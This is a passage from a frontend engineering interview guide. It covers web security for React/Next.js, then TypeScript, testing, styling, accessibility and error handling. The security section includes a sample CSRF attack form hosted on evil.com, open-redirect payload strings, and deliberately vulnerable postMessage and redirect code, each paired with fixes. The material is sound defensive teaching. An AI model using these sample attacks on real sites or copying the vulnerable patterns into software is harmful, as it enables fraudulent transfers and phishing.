- `localStorage`/`sessionStorage`: readable by any script on the origin → stolen by XSS, including XSS in a compromised npm package or third-party script. Avoid for long-lived or high-value tokens.
- **httpOnly + Secure + SameSite cookies**: not readable by JS. Pair with CSRF defences.
- Short-lived access tokens in memory + refresh token in an httpOnly cookie is a reasonable SPA pattern; a **BFF** is better for OAuth tokens (tokens never reach the browser).
- On logout: invalidate server-side, clear cookies, clear client caches (React Query, Redux persisted state, service worker caches containing user data).

## 23.6 CSRF (Cross-Site Request Forgery)

The attacker's site makes the victim's browser send a request to your site; the browser attaches your cookies automatically.

```html
<!-- on evil.com: the victim is logged in to bank.in -->
<form action="https://bank.in/api/transfer" method="POST" id="f">
  <input name="to" value="attacker" /><input name="amount" value="50000" />
</form>
<script>document.getElementById('f').submit()</script>
```

Defences (layered):

1. **`SameSite=Lax` (or `Strict`) cookies**: not sent on cross-site POSTs. Lax is the browser default for cookies without the attribute in Chromium, but set it explicitly.
2. **Never change state on GET** (Lax still sends cookies on top-level GET navigations).
3. **Check `Origin`/`Sec-Fetch-Site` headers** on state-changing requests (Next.js Server Actions do an Origin vs Host check automatically).
4. **CSRF tokens** (synchronizer token or double-submit cookie) for older browsers / when you need `SameSite=None` (cross-site embeds).
5. JSON APIs requiring `Content-Type: application/json` force a CORS preflight for cross-origin requests, which blocks simple-form CSRF, but don't rely on that alone (and only if CORS is strict).

**Note:** CORS is **not** a CSRF defence. CORS controls whether a cross-origin script can *read* the response; a form POST still *sends* and the server still *acts*.

## 23.7 CORS (what the frontend dev must understand)

```
 Browser on https://app.shop.in calls https://api.shop.in/orders with credentials
   1. (non-simple request) PREFLIGHT: OPTIONS /orders
        Origin: https://app.shop.in
        Access-Control-Request-Method: POST
        Access-Control-Request-Headers: content-type, authorization
   2. Server answers:
        Access-Control-Allow-Origin: https://app.shop.in      (exact origin, NOT * with credentials)
        Access-Control-Allow-Credentials: true
        Access-Control-Allow-Methods: GET, POST
        Access-Control-Allow-Headers: content-type, authorization
   3. Browser sends the real request and lets JS read the response.
```

- "CORS error" is the **browser** protecting users; the request often reached the server. Postman doesn't care about CORS because it isn't a browser.
- Dangerous server misconfig: reflecting any `Origin` with `Allow-Credentials: true` lets any website read your users' data.
- Frontend fix for dev: a dev-server proxy (Vite `server.proxy`, Next rewrites), not `mode: 'no-cors'` (that gives you an opaque, unreadable response).

## 23.8 Clickjacking

The attacker loads your site in an invisible iframe and overlays a fake button ("Claim ₹500 cashback") exactly over your real "Confirm payment" button. Defence: `frame-ancestors 'none'` (or a specific allowlist) and `X-Frame-Options: DENY`.

## 23.9 Open redirects

```js
// VULNERABLE: /login?next=https://evil-shop.in/login
router.push(searchParams.get('next'));       // after login, user lands on a phishing clone
// Also dangerous: next=//evil.com (protocol-relative), next=/\evil.com (browser normalizes \ to /),
// next=javascript:... (if passed to location.href)

// FIX: allow only same-origin relative paths
function safeNext(next) {
  if (typeof next !== 'string' || !next.startsWith('/') || next.startsWith('//') || next.startsWith('/\\')) return '/';
  const url = new URL(next, window.location.origin);
  return url.origin === window.location.origin ? url.pathname + url.search + url.hash : '/';
}
```

Open redirects also break OAuth: a lax `redirect_uri` check can leak authorization codes (backend guide Ch 34).

## 23.10 `postMessage` security

Used for iframes, popups (OAuth/payment gateway windows), and micro-frontends.

```js
// RECEIVER: VULNERABLE: accepts messages from ANY origin and trusts the data
window.addEventListener('message', (e) => {
  document.getElementById('out').innerHTML = e.data.html;   // DOM XSS from any site that can open/frame us
});

// FIX: check origin with an exact match, validate the shape, never use HTML sinks
const TRUSTED = new Set(['https://checkout.payments.in']);
window.addEventListener('message', (e) => {
  if (!TRUSTED.has(e.origin)) return;                       // exact match (not .includes / endsWith tricks)
  if (typeof e.data !== 'object' || e.data?.type !== 'payment-result') return;
  setStatus(e.data.status === 'success' ? 'success' : 'failed');   // then CONFIRM with your server!
});

// SENDER: always specify the target origin, never '*' for sensitive data
popup.postMessage({ type: 'init', orderId }, 'https://checkout.payments.in');
```

Never trust a client-side "payment success" message; verify the payment with your backend (signature verification / server-to-server status check).

## 23.11 Secrets and data leaking into the bundle

- **Everything in the client bundle is public.** Minification is not encryption.
- In Next.js, only env vars prefixed `NEXT_PUBLIC_` are inlined into client code. In Vite, `VITE_`. Prefixing a secret with them = publishing it. A frequent real-world leak: `NEXT_PUBLIC_OPENAI_KEY`, `VITE_STRIPE_SECRET`, Firebase admin keys, or the Google Maps key without referrer restrictions.
- Public keys (Firebase web config, Stripe *publishable* key, Maps keys) are *meant* to be public, but must be **restricted** (referrer/domain restrictions, security rules, quotas).
- **Source maps** in production expose your original source. Upload them privately to your error tracker instead of serving them publicly, or accept the trade-off consciously.
- **RSC payload leaks**: props passed to Client Components are serialized into the page. Passing a full `user` DB object leaks `passwordHash`, `email`, internal flags. Use DTOs (Chapter 21.3). React has experimental **taint APIs** (`experimental_taintObjectReference`, `experimental_taintUniqueValue`) to make the build/runtime throw if a specific object or secret is passed to the client.
- `console.log` of tokens/PII in production, and analytics/session-replay tools capturing form fields (mask inputs!).
- URLs: don't put tokens or PII in query strings (they end up in logs, browser history, and `Referer` headers).

## 23.12 Server Actions & RSC: framework-level security

- Server Actions are **public POST endpoints** (Chapter 20.4): authenticate, authorize, validate, rate-limit inside each.
- Don't return more data than needed from actions; the return value goes to the client.
- `'use server'` files export **every** exported async function as an action. Don't export internal helpers from a `'use server'` file (keep them in a `server-only` module).
- **Keep the framework patched.** In December 2025, a critical vulnerability in React Server Components (**CVE-2025-55182**, nicknamed "React2Shell", CVSS 10.0) allowed **unauthenticated remote code execution** through unsafe deserialization of the RSC "Flight" request payload. It affected the `react-server-dom-*` packages used by frameworks like Next.js, and was fixed in patched React 19.x releases and the matching Next.js releases. Apps with no custom Server Actions could still be vulnerable just by supporting RSC. Lesson: subscribe to security advisories for your framework, run `npm audit`/Dependabot, and be able to ship a patch release within hours.

## 23.13 Third-party scripts and supply chain

- Every `<script src="https://third-party...">` (analytics, chat, A/B testing, ads) runs with **full access** to your page: it can read the DOM, form inputs, and non-httpOnly storage. A compromised vendor = compromised site. (Real example class: Magecart attacks skimming card details from checkout pages via injected scripts.)
- Minimize them, especially on login and checkout pages; use CSP to allowlist; prefer server-side integrations (server-side tagging).
- **Subresource Integrity (SRI)** for scripts from CDNs with fixed versions:

```html
<script src="https://cdn.example.com/lib@3.2.1/lib.min.js"
        integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC"
        crossorigin="anonymous"></script>
<!-- if the file's hash doesn't match (CDN compromised), the browser refuses to run it -->
```

- npm supply chain: commit **lockfiles**, use `npm ci` in CI, review new dependencies (popularity, maintainers, install scripts), consider `--ignore-scripts`, pin versions, enable Dependabot/Renovate, and watch for typosquats (`reacct-dom`). Real incidents: event-stream (2018), ua-parser-js (2021), the `node-ipc` protestware (2022), and the 2025 npm attacks where maintainers of very popular packages (chalk/debug) were phished and the "Shai-Hulud" worm spread through compromised packages.

## 23.14 Other client-side issues

- **Prototype pollution** in client code: merging untrusted JSON with a naive deep merge (`merge(config, JSON.parse(hash))`) lets `__proto__` keys pollute `Object.prototype`, which can lead to DOM XSS via "gadgets" in libraries. Use safe merges, `Object.create(null)`, or schema validation.
- **ReDoS**: catastrophic-backtracking regexes on user input freeze the main thread (e.g. `/(a+)+$/`). Keep validation regexes simple.
- **Sensitive data in storage**: IndexedDB/localStorage/service-worker caches persist on shared devices. Clear them on logout; don't store PII unnecessarily.
- **Autofill and `autocomplete`**: use correct values; `autocomplete="off"` on OTP/credit-card fields is often ignored by browsers, so design accordingly.
- **Client-side rate limiting/validation/price calculation is UX only.** The server must recompute.

## 23.15 Security checklist for a React/Next.js app

```
 [ ] No dangerouslySetInnerHTML with unsanitized data (DOMPurify / no HTML at all)
 [ ] URL protocol allowlist for user-provided links; rel="noopener noreferrer"
 [ ] Strict CSP (nonce-based), frame-ancestors, HSTS, nosniff, Referrer-Policy, Permissions-Policy
 [ ] Auth in httpOnly Secure SameSite cookies; no tokens in localStorage/URLs
 [ ] CSRF: SameSite + Origin checks (+ tokens if needed); no state change on GET
 [ ] Every Server Action / Route Handler: authN, authZ, Zod validation, rate limit
 [ ] Data Access Layer with DTOs; 'server-only' on server modules; no secrets in NEXT_PUBLIC_/VITE_
 [ ] Safe redirects (relative same-origin only); postMessage origin checks
 [ ] Third-party scripts minimized, CSP-allowlisted, SRI where possible; none on checkout if avoidable
 [ ] Dependencies: lockfile, npm ci, audit, Dependabot, patched framework (React/Next advisories)
 [ ] Logout clears server session + all client caches
 [ ] No sensitive data in logs, analytics, session replays (mask inputs) or public source maps
```

## 23.16 Interview follow-ups

**Q: Is React immune to XSS?**
No. It escapes text interpolation, but XSS still happens via `dangerouslySetInnerHTML`, `javascript:` URLs, direct DOM manipulation in refs/effects, spreading untrusted props, unsafe server-side script injection (JSON in `<script>`), and vulnerable third-party libraries.

**Q: How does CSP mitigate XSS?**
It tells the browser which script sources are allowed. With a nonce-based policy and no `unsafe-inline`, injected inline scripts and event handlers don't execute; `connect-src` limits where stolen data can be sent. It's defence in depth: it doesn't fix the injection, it limits the damage.

**Q: localStorage vs httpOnly cookie for JWTs?**
localStorage is readable by any JS on the origin, so XSS (including through a compromised dependency) can exfiltrate the token and use it from anywhere until it expires. httpOnly cookies can't be read by JS; they need CSRF protection (SameSite, Origin checks), which is a smaller, well-understood problem. Prefer httpOnly cookies; if you must use bearer tokens, keep them short-lived and in memory.

**Q: CORS vs CSRF?**
CORS is a browser mechanism that relaxes the same-origin policy for *reading* cross-origin responses. CSRF is an attack where a cross-site request *causes an action* using the victim's cookies. CORS doesn't stop the request from being sent; SameSite cookies, Origin checks and CSRF tokens do.

**Q: Your Next.js app uses middleware for auth. What's the risk?**
Middleware/proxy checks can be bypassed or misconfigured (matcher gaps; CVE-2025-29927 bypassed middleware via an internal header). Use middleware only for optimistic redirects, and enforce authorization in the data layer, Server Actions and Route Handlers.

**Q: A payment popup posts "success" back to your page. Do you mark the order paid?**
No. Verify `event.origin`, but treat the message only as a hint to check status. Confirm with your backend, which verifies with the payment gateway (signature/webhook/server-to-server API). The client can be spoofed.

---


# Part F: Engineering Quality

# Chapter 24: TypeScript for React

Almost every serious Indian product company expects TypeScript now. You don't need type gymnastics; you need these patterns.

## 24.1 Typing props

```tsx
type ButtonProps = {
  variant?: 'primary' | 'secondary' | 'danger';   // union of literals: autocomplete + typo-proof
  loading?: boolean;
  children: React.ReactNode;                       // anything renderable
} & React.ComponentPropsWithoutRef<'button'>;      // inherit ALL native button props (onClick, type, aria-*)

export function Button({ variant = 'primary', loading = false, children, ...rest }: ButtonProps) {
  return <button {...rest} data-variant={variant} disabled={loading || rest.disabled}>{children}</button>;
}
```

- `React.ReactNode`: anything renderable (string, number, element, array, null). Use for `children`.
- `React.ReactElement`: exactly one element (when you need to clone it or read its props).
- `React.ComponentProps<typeof Component>`: extract the props of an existing component.
- `React.ComponentPropsWithoutRef<'input'>` / `...WithRef`: native element props.
- Event types: `React.ChangeEvent<HTMLInputElement>`, `React.FormEvent<HTMLFormElement>`, `React.MouseEvent<HTMLButtonElement>`, `React.KeyboardEvent`.

## 24.2 Discriminated unions: make impossible states impossible

```tsx
type QueryState<T> =
  | { status: 'loading' }
  | { status: 'error'; error: Error }
  | { status: 'success'; data: T };

function render(state: QueryState<User[]>) {
  switch (state.status) {
    case 'loading': return <Spinner />;
    case 'error':   return <ErrorView error={state.error} />;   // TS knows `error` exists here
    case 'success': return <UserList users={state.data} />;     // and `data` here
    default: {
      const _exhaustive: never = state;   // compile error if a new status is added and not handled
      return _exhaustive;
    }
  }
}

// Props that depend on each other: either a link OR a button, never both
type ActionProps =
  | { as: 'link'; href: string; onClick?: never }
  | { as: 'button'; onClick: () => void; href?: never };
```

## 24.3 Generic components

```tsx
// A Select that works with ANY item type, with full type safety for getLabel/onChange.
type SelectProps<T> = {
  items: T[];
  value: T | null;
  getKey: (item: T) => string;
  getLabel: (item: T) => string;
  onChange: (item: T) => void;
};

export function Select<T>({ items, value, getKey, getLabel, onChange }: SelectProps<T>) {
  return (
    <select
      value={value ? getKey(value) : ''}
      onChange={(e) => {
        const found = items.find((i) => getKey(i) === e.target.value);
        if (found) onChange(found);
      }}
    >
      <option value="" disabled>Select…</option>
      {items.map((i) => <option key={getKey(i)} value={getKey(i)}>{getLabel(i)}</option>)}
    </select>
  );
}
// <Select items={cities} getKey={(c) => c.id} getLabel={(c) => c.name} onChange={(c) => setCity(c)} />
// T is inferred as City; onChange receives a City.
```

## 24.4 Typing hooks, refs, context, reducers

```tsx
const [user, setUser] = useState<User | null>(null);         // explicit when the initial value is null
const inputRef = useRef<HTMLInputElement>(null);             // DOM ref
const timerRef = useRef<ReturnType<typeof setTimeout> | null>(null);   // works in browser + Node typings

type Action = { type: 'add'; item: Item } | { type: 'remove'; id: string };
function reducer(state: State, action: Action): State { /* switch on action.type is fully typed */ return state; }

const AuthContext = createContext<AuthValue | null>(null);   // null default + a guard hook (Ch 8)

// Custom hook returning a tuple: use `as const` so it's [boolean, () => void], not (boolean | fn)[]
function useToggle(initial = false) {
  const [on, setOn] = useState(initial);
  const toggle = useCallback(() => setOn((v) => !v), []);
  return [on, toggle] as const;
}
```

## 24.5 Runtime validation: types don't exist at runtime

```ts
import { z } from 'zod';

const Product = z.object({ id: z.string(), name: z.string(), price: z.number().nonnegative() });
type Product = z.infer<typeof Product>;           // one source of truth for type AND validation

async function getProduct(id: string): Promise<Product> {
  const json = await fetch(`/api/products/${id}`).then((r) => r.json());
  return Product.parse(json);   // throws a clear error if the API changed shape, instead of
                                // "cannot read property 'toFixed' of undefined" three screens later
}
```

`as SomeType` is a lie you tell the compiler; parsing is a check. Validate at the boundaries (API responses, URL params, localStorage, `postMessage`, forms).

## 24.6 Useful utility types

`Partial<T>`, `Required<T>`, `Pick<T, 'a' | 'b'>`, `Omit<T, 'password'>`, `Record<string, T>`, `ReturnType<typeof fn>`, `Awaited<ReturnType<typeof asyncFn>>`, `NonNullable<T>`, `Parameters<typeof fn>`, the `satisfies` operator (check a value against a type without widening it).

## 24.7 Interview follow-ups

**Q: `interface` vs `type`?**
Both describe object shapes. Interfaces can be reopened (declaration merging) and extended with `extends`; types can express unions, intersections, mapped and conditional types. Many teams use `type` for props and unions, and `interface` for public extendable contracts. Consistency matters more than the choice.

**Q: How do you type a component that accepts all native button props?**
`React.ComponentPropsWithoutRef<'button'>` (intersected with your own props), and forward `...rest`.

**Q: Why validate API responses if you have TypeScript?**
TypeScript types are erased at compile time and only describe what you *expect*. The network can return anything. Runtime validation (Zod) at boundaries turns silent wrong-shape bugs into clear, early errors.

---

# Chapter 25: Testing

## 25.1 What to test (the testing trophy)

```
          /\        E2E (Playwright): a few critical journeys: login, checkout, payment
         /  \
        /----\      INTEGRATION (React Testing Library + MSW): MOST tests. Render a feature,
       /      \     interact like a user, mock only the network
      /--------\
     /  UNIT    \   pure functions: reducers, formatters, validation, hooks with logic
    /------------\
   STATIC ANALYSIS: TypeScript, ESLint (react-hooks, jsx-a11y), Prettier
```

The Testing Library philosophy: **"The more your tests resemble the way your software is used, the more confidence they can give you."** Test behaviour (what the user sees and does), not implementation details (state variable names, internal methods, which hook was called).

## 25.2 Setup: Vitest + React Testing Library + MSW

```js
// vitest.config.js
import { defineConfig } from 'vitest/config';
import react from '@vitejs/plugin-react';
export default defineConfig({
  plugins: [react()],
  test: { environment: 'jsdom', setupFiles: ['./test/setup.js'], globals: true },
});

// test/setup.js
import '@testing-library/jest-dom/vitest';    // matchers like toBeInTheDocument, toBeDisabled
import { server } from './msw-server';
beforeAll(() => server.listen({ onUnhandledRequest: 'error' }));  // fail on un-mocked requests
afterEach(() => server.resetHandlers());
afterAll(() => server.close());
```

```js
// test/msw-server.js: Mock Service Worker intercepts fetch at the network level, so your
// real fetch code, TanStack Query and error handling are all exercised.
import { setupServer } from 'msw/node';
import { http, HttpResponse } from 'msw';

export const server = setupServer(
  http.get('/api/products', ({ request }) => {
    const q = new URL(request.url).searchParams.get('q') ?? '';
    const all = [{ id: '1', name: 'Red Shoes' }, { id: '2', name: 'Blue Shirt' }];
    return HttpResponse.json({ items: all.filter((p) => p.name.toLowerCase().includes(q.toLowerCase())) });
  })
);
```

## 25.3 A realistic integration test

```jsx
import { render, screen, waitFor } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { http, HttpResponse } from 'msw';
import { QueryClient, QueryClientProvider } from '@tanstack/react-query';
import { server } from '../test/msw-server';
import { ProductSearch } from './ProductSearch';

function renderWithClient(ui) {
  // New client per test: no cache leaking between tests; no retries so errors show fast
  const client = new QueryClient({ defaultOptions: { queries: { retry: false } } });
  return render(<QueryClientProvider client={client}>{ui}</QueryClientProvider>);
}

test('searches and shows matching products', async () => {
  const user = userEvent.setup();               // simulates real typing (keydown/input/keyup)
  renderWithClient(<ProductSearch />);

  // Query by ROLE + accessible name: how users and screen readers find things.
  // If this query fails, your component probably has an a11y problem too.
  await user.type(screen.getByRole('searchbox', { name: /search products/i }), 'shoe');

  // findBy* waits (retries) until the element appears: handles debounce + async fetch
  expect(await screen.findByText('Red Shoes')).toBeInTheDocument();
  expect(screen.queryByText('Blue Shirt')).not.toBeInTheDocument();   // queryBy* returns null instead of throwing
});

test('shows an error state when the API fails', async () => {
  server.use(http.get('/api/products', () => new HttpResponse(null, { status: 500 })));  // per-test override
  const user = userEvent.setup();
  renderWithClient(<ProductSearch />);
  await user.type(screen.getByRole('searchbox', { name: /search products/i }), 'x');
  expect(await screen.findByRole('alert')).toHaveTextContent(/something went wrong/i);
});
```

Query priority: `getByRole` > `getByLabelText` > `getByPlaceholderText` > `getByText` > `getByTestId` (last resort). `getBy` throws if not found, `queryBy` returns null (use for asserting absence), `findBy` is async and waits.

## 25.4 Testing tricky things

- **Timers / debounce:** `vi.useFakeTimers()` and `await vi.advanceTimersByTimeAsync(300)`, with `userEvent.setup({ advanceTimers: vi.advanceTimersByTime })`.
- **Context/providers:** a custom `render` that wraps providers (router, query client, theme).
- **Hooks:** `renderHook` (Chapter 9.4).
- **Accessibility:** `jest-axe`/`vitest-axe` to catch common a11y violations in components.
- **Server Components:** async RSCs are best covered with E2E tests (unit-test the data functions separately).

## 25.5 E2E with Playwright

```ts
import { test, expect } from '@playwright/test';

test('user can log in and see orders', async ({ page }) => {
  await page.goto('/login');
  await page.getByLabel('Email').fill('test@example.com');
  await page.getByLabel('Password').fill(process.env.E2E_PASSWORD!);   // test account; never real creds in code
  await page.getByRole('button', { name: 'Sign in' }).click();
  await expect(page).toHaveURL(/\/dashboard/);
  await expect(page.getByRole('heading', { name: 'Your orders' })).toBeVisible();   // auto-waits
});
```

Keep E2E tests few, stable and focused on revenue-critical paths. Use seeded test data, run them against a preview deployment in CI, and record traces only on failure.

## 25.6 Interview follow-ups

**Q: Why React Testing Library over Enzyme-style testing?**
RTL tests behaviour through the DOM the way users interact, so tests survive refactors (renaming state, switching to a reducer) and catch accessibility issues. Enzyme encouraged testing internals (state, instance methods), which breaks on refactors without catching real bugs. Enzyme also has no React 18+ support.

**Q: Why MSW instead of mocking fetch or the API module?**
MSW intercepts at the network level, so the real fetch code, headers, error handling, retries and caching run. The same handlers work in tests, Storybook and local development.

**Q: `getBy` vs `queryBy` vs `findBy`?**
`getBy`: synchronous, throws if missing. `queryBy`: synchronous, returns null (for asserting absence). `findBy`: returns a promise and retries until found or timeout (for async UI).

---

# Chapter 26: Styling at Scale

## 26.1 Options and trade-offs

| Approach | How it works | Pros | Cons |
|---|---|---|---|
| Global CSS / BEM | Plain CSS with naming conventions | No tooling | Global namespace collisions, dead CSS piles up |
| **CSS Modules** | `.btn` → `Button_btn__x7a2` scoped per file at build | Scoped, zero runtime, works with RSC | Dynamic styling via class switching |
| **Tailwind CSS** | Utility classes in markup; unused classes purged at build | Fast to build, consistent design tokens, tiny CSS | Long class lists, needs discipline (extract components) |
| Runtime CSS-in-JS (styled-components, Emotion) | Styles generated in JS at runtime | Dynamic props-based styles, colocated | Runtime cost (style injection during render), **poor fit for Server Components/streaming** |
| Zero-runtime CSS-in-JS (vanilla-extract, Panda, StyleX, Linaria) | Written in TS, extracted to static CSS at build | Type-safe, no runtime | Build setup |

Industry direction: **Tailwind or CSS Modules (plus CSS variables for theming)**, and zero-runtime CSS-in-JS for design systems. Runtime CSS-in-JS is declining because of its render-time cost and its incompatibility with Server Components.

## 26.2 Patterns that matter

```tsx
// Theming with CSS variables: switching theme changes ONE attribute, no React re-render of every component
// globals.css
// :root { --bg: #fff; --fg: #111; --brand: #0b3d91; }
// [data-theme='dark'] { --bg: #0d1117; --fg: #e6edf3; }
document.documentElement.dataset.theme = 'dark';

// Tailwind: conditional classes with clsx + tailwind-merge (resolves conflicting utilities)
import { clsx } from 'clsx';
import { twMerge } from 'tailwind-merge';
const cn = (...inputs: any[]) => twMerge(clsx(inputs));
<button className={cn('px-4 py-2 rounded', variant === 'danger' && 'bg-red-600 text-white', className)} />
```

- **Design tokens** (colors, spacing, radii, typography) defined once; components use tokens, never raw hex values.
- **Responsive**: mobile-first media queries; **container queries** (`@container`) for components that adapt to their container, not the viewport.
- Respect `prefers-reduced-motion` and `prefers-color-scheme`.
- **Security note:** never build CSS from user input (`style={{ background: userValue }}` with `url(...)` can leak data or load trackers); use allowlists.

## 26.3 Interview follow-ups

**Q: Why is runtime CSS-in-JS a problem with Server Components?**
It relies on React context and injecting styles during render on the client; Server Components have no context or client runtime, and the injection adds render cost and complicates streaming. Zero-runtime or static CSS avoids both.

**Q: How do you implement dark mode without a flash?**
CSS variables for colors, a `data-theme` attribute on `<html>`, set by a tiny blocking inline script in `<head>` that reads the saved preference (or `prefers-color-scheme`) before first paint; `suppressHydrationWarning` on `<html>` in SSR frameworks.

---

# Chapter 27: Accessibility (a11y)

## 27.1 Why it matters

About 1 in 6 people worldwide lives with some disability. Accessibility is a legal requirement in many markets (India's Rights of Persons with Disabilities Act 2016 and the GIGW guidelines for government sites; ADA/EAA abroad, which matters for Indian companies serving global clients). It also improves SEO and usability for everyone (keyboard power users, people on bad screens in sunlight). Interviewers at product companies (Atlassian, Microsoft, Google, Flipkart) check a11y in machine-coding rounds.

## 27.2 The rules that cover 80%

1. **Use semantic HTML first.** `<button>` is focusable, works with Enter/Space and is announced as a button. A `<div onClick>` is none of those.

```jsx
// BAD: not focusable, no keyboard support, not announced as a button
<div className="btn" onClick={save}>Save</div>

// GOOD
<button type="button" onClick={save}>Save</button>
// Links navigate (<a href>), buttons act (<button>). Don't swap them.
```

2. **Every input has a label**: `<label htmlFor="email">` or `aria-label` for icon-only controls (`<button aria-label="Close dialog"><XIcon aria-hidden /></button>`).
3. **Images**: meaningful `alt`; decorative images get `alt=""`.
4. **Keyboard**: everything works with Tab/Shift+Tab/Enter/Space/Escape/arrow keys; a **visible focus indicator** (never `outline: none` without a replacement; use `:focus-visible`).
5. **Color contrast**: 4.5:1 for normal text (WCAG AA). Don't convey info by color alone (error = red *and* an icon/text).
6. **Headings in order** (`h1` → `h2` → `h3`), and landmarks (`<header> <nav> <main> <footer>`), so screen-reader users can navigate.
7. **Announce dynamic changes**: `role="status"` (polite) for "Saved", `role="alert"` (assertive) for errors. An `aria-live` region must already be in the DOM before its content changes.
8. **ARIA is a last resort**: "No ARIA is better than bad ARIA." Use it to fill gaps native HTML can't (e.g. `aria-expanded` on a disclosure button, `aria-current="page"` on the active nav link).

## 27.3 An accessible modal dialog (classic interview task)

Option 1: the native `<dialog>` element now handles most of it (focus trap via `showModal()`, Escape to close, `::backdrop`, top layer above all z-indexes):

```jsx
function Modal({ open, onClose, title, children }) {
  const ref = useRef(null);
  useEffect(() => {
    const dialog = ref.current;
    if (open && !dialog.open) dialog.showModal();   // modal: inert background + focus inside
    if (!open && dialog.open) dialog.close();
  }, [open]);
  return (
    <dialog
      ref={ref}
      aria-labelledby="modal-title"
      onClose={onClose}                                   // fires on Escape too
      onClick={(e) => { if (e.target === ref.current) onClose(); }}   // click on backdrop
    >
      <h2 id="modal-title">{title}</h2>
      {children}
      <button onClick={onClose}>Close</button>
    </dialog>
  );
}
```

Option 2: a custom modal. You must implement everything yourself:

```jsx
function CustomModal({ open, onClose, title, children }) {
  const dialogRef = useRef(null);
  const previouslyFocused = useRef(null);

  useEffect(() => {
    if (!open) return;
    previouslyFocused.current = document.activeElement;   // 1. remember who opened it
    const dialog = dialogRef.current;
    const focusables = () => dialog.querySelectorAll(
      'a[href], button:not([disabled]), input:not([disabled]), select, textarea, [tabindex]:not([tabindex="-1"])'
    );
    (focusables()[0] ?? dialog).focus();                  // 2. move focus inside

    function onKeyDown(e) {
      if (e.key === 'Escape') { e.stopPropagation(); onClose(); return; }  // 3. Escape closes
      if (e.key !== 'Tab') return;
      const els = [...focusables()];                       // 4. trap Tab inside the dialog
      if (els.length === 0) { e.preventDefault(); return; }
      const first = els[0], last = els[els.length - 1];
      if (e.shiftKey && document.activeElement === first) { e.preventDefault(); last.focus(); }
      else if (!e.shiftKey && document.activeElement === last) { e.preventDefault(); first.focus(); }
    }
    document.addEventListener('keydown', onKeyDown);
    document.body.style.overflow = 'hidden';               // 5. stop background scroll
    return () => {
      document.removeEventListener('keydown', onKeyDown);
      document.body.style.overflow = '';
      previouslyFocused.current?.focus?.();                // 6. restore focus to the opener
    };
  }, [open, onClose]);

  if (!open) return null;
  return createPortal(
    <div className="backdrop" onMouseDown={onClose}>
      <div
        ref={dialogRef} role="dialog" aria-modal="true" aria-labelledby="cm-title" tabIndex={-1}
        onMouseDown={(e) => e.stopPropagation()}           // clicks inside don't close it
      >
        <h2 id="cm-title">{title}</h2>
        {children}
      </div>
    </div>,
    document.body
  );
  // 7. Ideally also set `inert` on the rest of the app so screen readers can't wander behind the modal.
}
```

In production, use a tested headless library (Radix UI, React Aria, Headless UI, Ariakit) for dialogs, menus, comboboxes, tabs and tooltips: the WAI-ARIA patterns are subtle.

## 27.4 Testing accessibility

- Keyboard-only walkthrough (unplug the mouse).
- A screen reader: NVDA (Windows, free), VoiceOver (Mac/iOS), TalkBack (Android: most of your Indian users).
- Lighthouse / axe DevTools; `eslint-plugin-jsx-a11y`; `jest-axe` in tests; RTL's `getByRole` queries.

## 27.5 Interview follow-ups

**Q: What makes a custom dropdown accessible?**
A button trigger with `aria-haspopup` and `aria-expanded`, a list with `role="listbox"` (or a menu pattern for actions), options with `role="option"` and `aria-selected`, arrow-key navigation (`aria-activedescendant` or roving tabindex), Enter/Space to select, Escape to close and return focus, typeahead, and a click-outside close. Or use native `<select>` when possible.

**Q: What does `aria-live` do?**
It marks a region whose content changes are announced by screen readers: `polite` waits for the user to be idle, `assertive` interrupts. The region must exist before the update.

**Q: How do you handle focus on route changes in an SPA?**
Move focus to the main heading or a skip target of the new page (or announce the page title in a live region), update `document.title`, and restore scroll.

---


# Chapter 28: Error Handling & Frontend Observability

## 28.1 Error boundaries

An uncaught error during rendering **unmounts the whole React tree** (white screen) since React 16. Error boundaries catch render errors in their subtree and show a fallback instead.

```jsx
// Error boundaries are still CLASS components (no hook equivalent yet). Most apps use
// the react-error-boundary package, which wraps this.
class ErrorBoundary extends React.Component {
  state = { error: null };
  static getDerivedStateFromError(error) { return { error }; }      // render fallback next
  componentDidCatch(error, info) {
    // report with the component stack, so you know WHERE in the tree it failed
    reportError(error, { componentStack: info.componentStack });
  }
  render() {
    if (this.state.error) return this.props.fallback({ error: this.state.error, reset: () => this.setState({ error: null }) });
    return this.props.children;
  }
}
```

```jsx
import { ErrorBoundary } from 'react-error-boundary';
import { QueryErrorResetBoundary } from '@tanstack/react-query';

<QueryErrorResetBoundary>
  {({ reset }) => (
    <ErrorBoundary
      onReset={reset}                          // retry also resets failed queries
      resetKeys={[productId]}                  // auto-reset when navigating to another product
      fallbackRender={({ error, resetErrorBoundary }) => (
        <div role="alert">
          <p>Couldn't load this section.</p>
          <button onClick={resetErrorBoundary}>Try again</button>
        </div>
      )}
    >
      <ProductDetails id={productId} />
    </ErrorBoundary>
  )}
</QueryErrorResetBoundary>
```

**What error boundaries do NOT catch:** errors in event handlers (use try/catch there), async code (`setTimeout`, promises outside render), SSR errors, and errors in the boundary itself. Wrap **granularly**: one at the app root (last resort), one per route, one around independent widgets (a failing recommendations carousel shouldn't kill checkout).

React 19 adds root-level hooks: `createRoot(el, { onCaughtError, onUncaughtError, onRecoverableError })` for centralized reporting.

In Next.js: `error.tsx` per route segment (a Client Component receiving `error` and `reset`), `global-error.tsx` for the root layout, `not-found.tsx` for 404s. Server errors are sanitized in production: the client only gets a `digest` you can match to server logs (no stack trace leakage).

## 28.2 Handling async errors well

```jsx
async function handleSave() {
  try {
    await saveProfile(form);
    toast.success('Saved');
  } catch (err) {
    // Map errors to user-friendly messages; keep the technical detail for logs
    if (err.status === 401) return redirectToLogin();
    if (err.status === 409) return setError('This was changed by someone else. Reload to see the latest.');
    if (!navigator.onLine) return setError("You're offline. We'll retry when you're back.");
    reportError(err);
    setError('Something went wrong. Please try again.');
  }
}
window.addEventListener('unhandledrejection', (e) => reportError(e.reason));   // safety net
```

## 28.3 Frontend observability

You can't SSH into a user's phone. You need:

| Signal | Tool | What you learn |
|---|---|---|
| **Errors** with stack traces, breadcrumbs, release, browser, user ID | Sentry, Datadog RUM, Bugsnag | What broke, for whom, since which deploy |
| **RUM performance** (web vitals per page/device/country) | `web-vitals` → your backend, Sentry, Datadog, SpeedCurve, Vercel Analytics | Real user LCP/INP/CLS at p75 |
| **Session replay** | Sentry Replay, LogRocket, PostHog | What the user did before the error (mask PII!) |
| **Product analytics** | PostHog, Mixpanel, GA4 | Funnels, feature usage |
| **Distributed tracing** | OpenTelemetry browser SDK, `traceparent` header | Connect a slow click to the slow backend span |

Must-dos:

